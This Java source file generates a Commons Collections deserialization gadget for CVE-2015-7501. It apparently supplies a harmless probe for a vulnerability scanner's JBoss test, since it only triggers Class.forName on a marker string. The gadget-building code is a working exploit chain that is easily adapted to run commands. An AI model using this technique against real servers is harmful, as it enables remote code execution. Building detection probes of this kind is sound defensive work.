// Generates the CVE-2015-7501 probe gadget used by tests/vulnerabilities/jboss/CVE-2015-7501.yaml:
// HashSet{TiedMapEntry(LazyMap(ChainedTransformer[ConstantTransformer(Class.class),
//   InvokerTransformer("forName", [String], [<marker>])]))} — deserializing it only calls
// Class.forName(<marker>). Prints the ObjectOutputStream bytes as hex.
//   javac -cp commons-collections-3.1.jar GenGadget.java
//   java -cp .:commons-collections-3.1.jar GenGadget Noctis_XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
// Feed the hex to InvokerServlet (with CC 3.1 / 3.2.2 on the classpath) to get the
// exception bytes embedded in ../server.py. Not part of the image.
import org.apache.commons.collections.*;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.LazyMap;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import java.io.*; import java.util.*; import java.lang.reflect.*;
public class GenGadget {
  public static void main(String[] a) throws Exception {
    String marker = a[0];
    Transformer[] real = new Transformer[]{
      new ConstantTransformer(Class.class),
      new InvokerTransformer("forName", new Class[]{String.class}, new Object[]{marker})};
    ChainedTransformer chain = new ChainedTransformer(new Transformer[]{new ConstantTransformer(1)});
    Map inner = new HashMap();
    Map lazy = LazyMap.decorate(inner, chain);
    TiedMapEntry tme = new TiedMapEntry(lazy, "noctis");
    HashSet set = new HashSet(1);
    set.add(tme);
    lazy.remove("noctis");
    Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
    f.setAccessible(true); f.set(chain, real);
    ByteArrayOutputStream bo = new ByteArrayOutputStream();
    new ObjectOutputStream(bo).writeObject(set);
    StringBuilder sb = new StringBuilder();
    for (byte b : bo.toByteArray()) sb.append(String.format("%02x", b));
    System.out.println(sb);
  }
}
